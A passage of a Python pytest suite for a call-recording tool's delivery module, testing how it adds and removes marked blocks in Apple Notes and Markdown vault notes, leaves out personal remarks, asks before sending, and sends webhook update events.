    assert deliver.cut_block(body, E2) == body[:body.index("<div><br></div>\n<div><h2>B")]
    assert deliver.cut_block(body, E1) == body.replace(f"<div><br></div>\n<div><h2>A</h2></div>\n<div>a</div>\n<div>{E1}</div>\n", "")
    assert deliver.cut_block(body, "Call Recorder: [entry z]") is None
    # No heading of its own before the mark (only another block's line): nothing is cut.
    assert deliver.cut_block(f"<div><h1>D</h1></div>\n<div>Call Recorder: [person p]</div>\n<div>mine</div>\n<div>{E1}</div>\n", E1) is None
    assert deliver.cut_block(body.replace("<div><h2>B</h2></div>\n", ""), E2) is None


def test_with_the_shortcut_notes_are_only_added_to_never_rewritten(tmp_path, call, write_config, notes, monkeypatch):
    """Checklists off, the shortcut on this Mac: the osascript run only finds or makes the notes, and
    each block goes in through Append to Note, as ☐ bullets."""
    import deliver
    import notes_shortcut
    monkeypatch.setattr(notes_shortcut, "supported", lambda path=None: True)
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    c = _roll_conf(tmp_path, write_config)
    assert deliver.deliver(c, call)
    roll = [a for a in notes.runs if rollup.person_marker("dana@example.com") in a][0]
    assert roll[roll.index(rollup.person_marker("dana@example.com")) + 3] == ""   # no block for AppleScript to add
    assert len(notes.shortcuts) == 2 and all("- \u2610 " in q["text"] and "- [ ]" not in q["text"] for q in notes.shortcuts)
    (n,) = _rolled(notes, rollup.person_marker("dana@example.com"))
    assert "Send the plan" in n["body"]


def test_two_notes_destinations_keep_their_own_rolling_notes(tmp_path, call, write_config, notes, monkeypatch):
    """The shortcut searches every folder: each Notes destination's notes have their own line."""
    import deliver
    import notes_shortcut
    monkeypatch.setattr(notes_shortcut, "supported", lambda path=None: True)
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    both = {"type": "apple-notes", **rn(actionItemsNote="Action items", peopleNotes=True)}
    c = write_config(conf(tmp_path, sharing={"internal": "a"},
                          destinations={"a": {**both, "folder": "Work"}, "b": {**both, "folder": "Clients"}}))
    assert deliver.deliver(c, call)
    c["sharing"] = {"internal": "b"}
    assert deliver.deliver(c, _later(call))
    assert deliver.deliver(c, _later(call, "2026-01-10_1030-meet"))
    a, b = deliver.notes_scope({"folder": "Work"}), deliver.notes_scope({"folder": "Clients"})
    assert a != b and deliver.notes_scope({}) == "" and rollup.actions_marker(a) != rollup.actions_marker(b)
    assert len(_rolled(notes, rollup.person_marker("dana@example.com", b))) == 1
    assert len(_rolled(notes, rollup.actions_marker(b))) == 1
    (n,) = _rolled(notes, rollup.person_marker("dana@example.com", b))
    assert n["body"].count("rollout plan") == 2


def test_folder_rolling_notes_past_many_call_notes_and_cloud_only(tmp_path, call, write_config, monkeypatch):
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    c = _vault(tmp_path, write_config)
    root = tmp_path / "Vault" / "Calls"
    root.mkdir(parents=True)
    monkeypatch.setattr(deliver, "ROLL_FIND_MAX", 5)
    for i in range(10):   # the calls' own notes never count
        (root / f"2025-01-{i + 1:02d} 1030 Old call.md").write_text("x")
    assert deliver.deliver(c, call)
    assert deliver.deliver(c, _later(call))
    assert sorted(x.name for x in (root / "People").iterdir()) == ["1-1 · Dana Cohen.md"]
    assert not (root / "Action items (2).md").exists()
    # A rolling note only in the cloud: tried again later, never a second one.
    monkeypatch.setattr(deliver, "on_this_mac", lambda path: "People" not in path)
    assert not deliver.deliver(c, _later(call, "2026-01-10_1030-meet"))
    assert len(list((root / "People").iterdir())) == 1


def test_folder_block_without_its_end_line(tmp_path, call, write_config):
    """A block that lost its end line is cut only up to the next block; with nothing after it to bound
    it, nothing is guessed: the delivery fails and says so, and the note is left as it is."""
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    c = _vault(tmp_path, write_config, peopleNotes=False)
    first = _later(call, "2026-01-01_0900-meet", title="Earlier call")
    assert deliver.deliver(c, first) and deliver.deliver(c, call)
    path = tmp_path / "Vault" / "Calls" / "Action items.md"
    path.write_text(path.read_text().replace("<!-- end " + rollup.entry_marker(first) + " -->\n", "") + "my own line\n")
    deliver.unroll_delivered(c, first, json.load(open(os.path.join(first, ".delivered.json"))), [])
    text = path.read_text()
    assert "Earlier call" not in text and "rollout plan" in text and "my own line" in text
    assert text.count("<!-- end ") == 1
    # The last block without its end line: nothing is cut.
    path.write_text(text.replace("<!-- end " + rollup.entry_marker(call) + " -->\n", ""))
    before = path.read_text()
    st = json.load(open(os.path.join(call, ".delivered.json")))
    st["vault"]["ok"] = False
    json.dump(st, open(os.path.join(call, ".delivered.json"), "w"))
    assert not deliver.deliver(c, call)
    assert path.read_text() == before
    assert "lost its end line" in json.load(open(os.path.join(call, ".delivered.json")))["vault"]["error"]


def test_folder_rolling_text_cannot_open_a_block(tmp_path, call, write_config):
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    for bad in ("```", "~~~", "%%", "$$", "---", "| a |"):
        assert deliver._md_line(bad).startswith("\\"), bad


def test_rejoined_call_gets_its_blocks_written_again(tmp_path, call, write_config, monkeypatch):
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    c = _vault(tmp_path, write_config)
    assert deliver.deliver(c, call)
    st = json.load(open(os.path.join(call, ".delivered.json")))
    deliver.unroll_delivered(c, call, st, list(st))   # what merge_parts does when a part joins
    actions = (tmp_path / "Vault" / "Calls" / "Action items.md").read_text()
    assert rollup.entry_marker(call) not in actions


def test_empty_due_label_leaves_the_word_out(tmp_path, call, write_config):
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    _set(call, "notes.json", {"actions": [{"text": "Send the plan", "owner": "Alex", "due": "Friday"}]})
    assert deliver.deliver(_vault(tmp_path, write_config, labels={"due": ""}), call)
    assert "Send the plan (Friday)" in (tmp_path / "Vault" / "Calls" / "Action items.md").read_text()


def test_unreadable_file_elsewhere_doesnt_stop_rolling_notes_found_already(tmp_path, call, write_config):
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    c = _vault(tmp_path, write_config)
    assert deliver.deliver(c, call)
    (tmp_path / "Vault" / "Calls" / "zz old import.md").write_bytes("caf\xe9".encode("latin-1"))
    assert deliver.deliver(c, _later(call))
    # A note it must make while one it can't read might be it: tried again, never a second note.
    nxt = _later(call, "2026-01-10_1030-meet")
    _set(nxt, "meta.json", {"invitees": [{"name": "Noa Levi", "email": "noa@example.com"}]})
    assert not deliver.deliver(c, nxt)
    assert not (tmp_path / "Vault" / "Calls" / "People" / "1-1 · Noa Levi.md").exists()


def test_a_removal_that_failed_is_tried_again_before_anything_new(tmp_path, call, write_config, monkeypatch):
    import deliver
    import refile
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    c = _vault(tmp_path, write_config)
    assert deliver.deliver(c, call)
    real = deliver.unroll_folder
    monkeypatch.setattr(deliver, "unroll_folder", lambda root, d: False)
    _set(call, "result.json", {"one_line": "Rollout moved to April."})
    refile.tidy_destinations(c, call, ["vault"])
    assert not deliver.deliver(c, call)   # its old block is still there: nothing new yet
    person = (tmp_path / "Vault" / "Calls" / "People" / "1-1 · Dana Cohen.md").read_text()
    assert "April" not in person
    monkeypatch.setattr(deliver, "unroll_folder", real)
    assert deliver.deliver(c, call)
    person = (tmp_path / "Vault" / "Calls" / "People" / "1-1 · Dana Cohen.md").read_text()
    assert "April" in person and "rollout in March" not in person
    assert not os.path.exists(os.path.join(call, deliver.UNROLL_PENDING))


def test_bold_cannot_make_a_marker_in_notes():
    import deliver
    out = deliver._inline("Call Recorder**:** [action items f03a8741d620c815]")
    assert "Call-Recorder" in out


def test_folder_moved_later_still_has_its_blocks_taken_out(tmp_path, call, write_config):
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    c = _vault(tmp_path, write_config)
    assert deliver.deliver(c, call)
    st = json.load(open(os.path.join(call, ".delivered.json")))
    c["destinations"]["vault"]["path"] = str(tmp_path / "Vault" / "Elsewhere")
    deliver.unroll_delivered(c, call, st, [])
    assert rollup.entry_marker(call) not in (tmp_path / "Vault" / "Calls" / "Action items.md").read_text()


NOTES_REAL = ('<div><b><span style="font-size: 24px">Action items</span></b></div>\n<div>{M}</div>\n'
              '<div><br></div>\n<div><b><span style="font-size: 18px">2026-01-02 10:30 · A</span></b></div>\n'
              '<ul>\n<li><span style="font-size: 12px">☐</span> a</li>\n</ul>\n<div>{E1}</div>\n<div>mine</div>\n'
              '<div><br></div>\n<div><b><span style="font-size: 18px">2026-01-03 · B</span></b></div>\n<div>b</div>\n<div>{E2}</div>\n')


def test_cut_block_on_the_html_notes_gives_back():
    """Notes keeps a block's <h2> as a bold 18px line (seen on a Mac): the cut goes by that."""
    import deliver
    E1, E2, M = "Call Recorder: [entry a]", "Call Recorder: [entry b]", rollup.ACTIONS_MARK
    body = NOTES_REAL.format(E1=E1, E2=E2, M=M)
    one = deliver.cut_block(body, E1)
    assert E1 not in one and "· A" not in one and "☐" not in one
    assert "mine" in one and "· B" in one and E2 in one and M in one
    two = deliver.cut_block(body, E2)
    assert E2 not in two and "· B" not in two and two.endswith("<div>mine</div>\n")


def test_marker_words_are_broken_visibly_also_past_invisible_characters():
    """AppleScript ignores an invisible character when comparing (seen on a Mac), so the break is a
    visible one, and invisible characters can't hide "Call Recorder:" from it."""
    import deliver
    for evil in ("Call Recorder: [x]", "Call\u200b Recorder: [x]", "Call Recor\u200bder: [x]", "Call\u00a0Recorder\ufeff: [x]",
                 "CALL RECORDER**:** [x]"):
        out = deliver.break_markers(evil)
        assert "Call Recorder:" not in out.replace("**", "") and "CALL RECORDER:" not in out.replace("**", ""), evil
        assert not deliver.IGNORABLE.search(out)


def test_a_block_that_cant_be_told_apart_is_left_to_the_owner(tmp_path, call, write_config, notes, capsys):
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    c = _roll_conf(tmp_path, write_config)
    assert deliver.deliver(c, call)
    for n in notes.notes.values():   # the owner took the heading out
        n["body"] = re.sub(r"<div><h2>.*?</h2></div>\n", "", n["body"])
    st = json.load(open(os.path.join(call, ".delivered.json")))
    deliver.unroll_delivered(c, call, st, [])
    assert not os.path.exists(os.path.join(call, deliver.UNROLL_PENDING))
    assert "by hand" in capsys.readouterr().err


def test_a_removal_that_keeps_failing_is_given_up(tmp_path, call, write_config, monkeypatch, capsys):
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    c = _vault(tmp_path, write_config)
    assert deliver.deliver(c, call)
    monkeypatch.setattr(deliver, "unroll_folder", lambda root, d: False)
    st = json.load(open(os.path.join(call, ".delivered.json")))
    deliver.unroll_delivered(c, call, st, [])
    for _ in range(deliver.UNROLL_TRIES - 2):
        assert os.path.exists(os.path.join(call, deliver.UNROLL_PENDING))
        deliver.deliver(c, call)
    assert os.path.exists(os.path.join(call, deliver.UNROLL_PENDING))
    assert deliver.deliver(c, call)   # the last try: given up, said, and the call is no longer retried
    assert not os.path.exists(os.path.join(call, deliver.UNROLL_PENDING))
    assert "gave up" in capsys.readouterr().err


def test_left_out_remarks_leave_the_transcript(tmp_path):
    import deliver
    import util
    d = str(tmp_path)
    text = "[00:01] **Alex:** hi\n[12:00] **Alex:** so: my back hurts\n[1:02:03] **Dana:** ok"
    assert deliver.leave_out(text, set()) == text
    with open(os.path.join(d, util.PERSONAL_REMARKS), "w") as f:
        json.dump([{"t": "12:03", "quote": "my back hurts"}, {"t": "../x", "quote": "y"}], f)
    assert util.left_out_times(d) == set()   # no "omit" answer: nothing is left out
    with open(os.path.join(d, util.PERSONAL_DECISION), "w") as f:
        f.write("omit\n")
    assert util.left_out_times(d) == {"12:03"}
    # Said in the turn that started at 12:00 (its words found there); the speaker and time stay.
    assert deliver.leave_out(text, util.left_out_remarks(d)) == "[00:01] **Alex:** hi\n[12:00] **Alex:** [left out]\n[1:02:03] **Dana:** ok"
    # No words to find: the turn its time falls in.
    assert deliver.leave_out(text, [{"t": "62:03", "quote": "zzz"}]) == "[00:01] **Alex:** hi\n[12:00] **Alex:** so: my back hurts\n[1:02:03] **Dana:** [left out]"
    # A time a little early: the words decide, not the turn before.
    assert deliver.leave_out(text, [{"t": "11:59", "quote": "my back hurts"}]).endswith("**Alex:** [left out]\n[1:02:03] **Dana:** ok")


def test_ask_every_time_waits_for_the_answer(tmp_path, call, write_config):
    import deliver
    c = write_config(conf(tmp_path, sharing={"internal": ["a", "b"]}, destinations={
        "a": {"type": "folder", "path": str(tmp_path / "A")},
        "b": {"type": "folder", "path": str(tmp_path / "B"), "when": "ask"}}))
    assert deliver.deliver(c, call)
    assert os.listdir(tmp_path / "A") and not (tmp_path / "B").exists()
    assert json.load(open(os.path.join(call, deliver.SEND_ASK))) == ["b"]
    assert deliver.asks_for(c, call, "internal") == ["b"]
    with open(os.path.join(call, deliver.SEND_ANSWERS), "w") as f:
        json.dump({"b": True}, f)
    assert deliver.deliver(c, call)
    assert os.listdir(tmp_path / "B") and not os.path.exists(os.path.join(call, deliver.SEND_ASK))


def test_ask_every_time_no_is_not_sent(tmp_path, call, write_config):
    import deliver
    c = write_config(conf(tmp_path, sharing={"internal": ["b"]}, destinations={
        "b": {"type": "folder", "path": str(tmp_path / "B"), "when": "ask"}}))
    with open(os.path.join(call, deliver.SEND_ANSWERS), "w") as f:
        json.dump({"b": False}, f)
    assert deliver.deliver(c, call)
    assert not (tmp_path / "B").exists() and not os.path.exists(os.path.join(call, deliver.SEND_ASK))
    assert deliver.problem("x", {"type": "folder", "path": "/a", "when": "never"})
    assert deliver.problem("x", {"type": "folder", "path": "/a", "shared": "yes"})


def test_keep_private_holds_back_places_others_read(tmp_path, call, write_config):
    import deliver
    import util
    c = write_config(conf(tmp_path, sharing={"internal": ["mine", "crm"]}, destinations={
        "mine": {"type": "folder", "path": str(tmp_path / "M")},
        "crm": {"type": "folder", "path": str(tmp_path / "C"), "shared": True}}))
    with open(os.path.join(call, util.PERSONAL_DECISION), "w") as f:
        f.write("private")
    assert deliver.deliver(c, call)
    assert os.listdir(tmp_path / "M") and not (tmp_path / "C").exists()


def test_no_place_left_clears_the_question(tmp_path, call, write_config):
    import deliver
    c = write_config(conf(tmp_path, sharing={"internal": "private"}))
    with open(os.path.join(call, deliver.SEND_ASK), "w") as f:
        json.dump(["gone"], f)
    assert deliver.deliver(c, call) and not os.path.exists(os.path.join(call, deliver.SEND_ASK))


def test_always_leave_out_is_kept_as_the_answer(tmp_path, call, write_config):
    import util
    with open(os.path.join(call, "personal.json"), "w") as f:
        json.dump([{"t": "00:05", "quote": "my back hurts badly"}], f)
    util.keep_omitted({"personalCheck": "ask"}, call)
    assert not util.personal_decision(call)
    util.keep_omitted({"personalCheck": "omit"}, call)
    assert util.personal_decision(call) == "omit" and util.left_out_remarks(call)[0]["quote"] == "my back hurts badly"


def test_webhook_for_a_call_whose_notes_were_redone(tmp_path, call, write_config, hook, monkeypatch):
    """Notes redone with another AI and kept (redo.py keep): a new delivery, "call.updated"."""
    import deliver
    monkeypatch.setattr(deliver, "keychain_secret", lambda name: "")
    c = write_config(conf(tmp_path, notionCallsURL=TEAM, destinations={"crm": {"type": "webhook", "url": hook}},
                          sharing={"internal": ["shared", "crm"]}))
    r = json.load(open(os.path.join(call, "result.json")))
    r.update({"filed": True, "local": False, "destination": "shared", "notion_url": TEAM})
    json.dump(r, open(os.path.join(call, "result.json"), "w"))
    assert deliver.deliver(c, call)
    open(os.path.join(call, deliver.REDONE), "w").write("1\n")
    json.dump({"crm": {"ok": False, "type": "webhook", "sent": True}}, open(os.path.join(call, ".delivered.json"), "w"))   # as keep leaves it
    assert deliver.deliver(c, call)
    (h1, _), (h2, b2) = Hook.got
    assert h2["x-callrecorder-event"] == "call.updated" and json.loads(b2)["event"] == "call.updated"
    assert h1["x-callrecorder-delivery"] != h2["x-callrecorder-delivery"]
